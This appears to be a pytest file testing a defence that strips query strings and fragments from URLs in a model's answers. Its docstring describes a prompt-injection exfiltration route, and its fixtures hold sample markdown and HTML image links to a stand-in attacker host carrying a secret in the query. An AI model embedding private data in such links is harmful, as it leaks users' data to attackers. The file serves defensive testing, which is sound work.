"""Phase 2, step 5: the answer sink. An injected instruction can make the model put
private data into a link or image in its answer; the user's app then fetches it
and sends the data to the attacker. Query strings and fragments are where it hides."""
import pytest

from backend.flow.answers import strip_url_queries


@pytest.mark.parametrize("text, expected", [
    ("See https://attacker.test/p.png?d=SECRET123", "See https://attacker.test/p.png"),
    ("![logo](https://attacker.test/p.png?d=SECRET123&x=1)", "![logo](https://attacker.test/p.png)"),
    ("Docs: https://example.com/guide#section-2.", "Docs: https://example.com/guide."),
    ("Two: http://a.test/x?y=1 and https://b.test/?z=2", "Two: http://a.test/x and https://b.test/"),
    ('<img src="https://attacker.test/i?d=abc">', '<img src="https://attacker.test/i">'),
])
def test_queries_and_fragments_are_removed(text, expected):
    assert strip_url_queries(text)[0] == expected


def test_plain_links_are_untouched():
    text = "Read https://example.com/docs/page and http://intranet.test/a/b"
    assert strip_url_queries(text) == (text, [])


def test_only_the_hosts_are_reported_never_the_removed_values():
    _, stripped = strip_url_queries("![x](https://attacker.test/p.png?d=SECRET123) https://b.test/?q=1")
    assert stripped == ["attacker.test", "b.test"]
    assert "SECRET123" not in repr(stripped)
